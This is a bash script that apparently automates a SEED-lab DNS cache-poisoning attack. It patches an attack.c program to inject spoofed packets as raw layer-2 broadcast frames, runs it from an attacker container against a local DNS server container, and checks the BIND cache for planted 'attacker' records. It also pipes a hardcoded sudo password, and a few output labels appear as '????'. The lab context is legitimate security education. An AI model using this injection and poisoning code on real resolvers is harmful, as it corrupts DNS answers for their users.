#!/bin/bash
D="sudo -S"
c() { printf 'dees\n' | $D docker exec "$@" 2>&1; }
cd /home/seed/lab13/remote/volumes || exit 1
python3 - <<'PY'
s = open('attack.c').read()
# add L2 header includes
s = s.replace('#include <time.h>', '''#include <time.h>
#include <netpacket/packet.h>
#include <net/if.h>
#include <net/ethernet.h>''')
# add global for L2 socket
s = s.replace('/* one socket per packet (SEED original style) */', '''static int g_pkt = -1;   /* AF_PACKET socket (L2 injection) */''')
# init function left empty already; add packet socket init
s = s.replace('void init_socket(void);', 'void init_socket(void);\nvoid init_packet_socket(const char *ifname);')
# main: use argv
s = s.replace('int main()\n{', '''int main(int argc, char **argv)
{''')
s = s.replace('    srand(time(NULL));', '''    srand(time(NULL));
    if (argc > 1) { init_packet_socket(argv[1]); }''')
# replace send_raw_packet with L2 version when g_pkt valid
s = s.replace('''void send_raw_packet(char *buffer, int pkt_size)
{
    struct sockaddr_in dest_info;
    int enable = 1;
    memset(&dest_info, 0, sizeof(dest_info));

    int sock = socket(AF_INET, SOCK_RAW, IPPROTO_RAW);''', '''void init_packet_socket(const char *ifname)
{
    g_pkt = socket(AF_PACKET, SOCK_RAW, htons(ETH_P_ALL));
    if (g_pkt < 0) { perror("AF_PACKET socket"); exit(1); }
    struct sockaddr_ll sll;
    memset(&sll, 0, sizeof(sll));
    sll.sll_family   = AF_PACKET;
    sll.sll_ifindex  = if_nametoindex(ifname);
    sll.sll_protocol = htons(ETH_P_ALL);
    if (sll.sll_ifindex == 0) { fprintf(stderr, "bad iface %s\n", ifname); exit(1); }
    if (bind(g_pkt, (struct sockaddr *)&sll, sizeof(sll)) < 0) { perror("bind"); exit(1); }
    printf("[*] L2 injection on %s\\n", ifname); fflush(stdout);
}

void send_raw_packet(char *buffer, int pkt_size)
{
    struct sockaddr_in dest_info;
    int enable = 1;
    memset(&dest_info, 0, sizeof(dest_info));

    if (g_pkt >= 0) {
        /* L2: broadcast frame straight onto the bridge, bypassing IP routing/NAT */
        static unsigned char frame[2048];
        memset(frame, 0xff, 6);
        frame[6]=0x02; frame[7]=0x00; frame[8]=0x00; frame[9]=0x00;
        frame[10]=0x00; frame[11]=0x01;
        frame[12]=0x08; frame[13]=0x00;
        memcpy(frame + 14, buffer, pkt_size);
        send(g_pkt, frame, pkt_size + 14, 0);
        return;
    }

    int sock = socket(AF_INET, SOCK_RAW, IPPROTO_RAW);''')
open('attack.c','w').write(s)
print('patched L2')
PY
gcc -O2 -o attack attack.c || exit 1
echo "build ok"

IFACE=$(ip -br addr | awk '/10\.9\.0\.1\//{print $1; exit}')
echo "IFACE=$IFACE"
c local-dns-server-10.9.0.53 pkill tcpdump 2>/dev/null
printf 'dees\n' | $D docker exec -d local-dns-server-10.9.0.53 tcpdump -i eth0 -n -s0 -w /tmp/c3.pcap 'udp and dst port 33333'
sleep 1
printf 'dees\n' | $D docker exec -d -w /volumes seed-attacker timeout 40 ./attack $IFACE
sleep 5
c local-dns-server-10.9.0.53 pkill -INT tcpdump
sleep 1
echo "--- ????"
c local-dns-server-10.9.0.53 tcpdump -r /tmp/c3.pcap -nn 2>&1 | awk '{print $3}' | sort | uniq -c | sort -rn | head -8

echo "=== ?????"
sleep 36
c local-dns-server-10.9.0.53 rndc dumpdb -cache
echo "--- attacker ??"
c local-dns-server-10.9.0.53 grep -c attacker /var/cache/bind/dump.db
c local-dns-server-10.9.0.53 grep -n attacker /var/cache/bind/dump.db | head -3
c seed-attacker pkill -f attack 2>/dev/null
echo "=== DONE"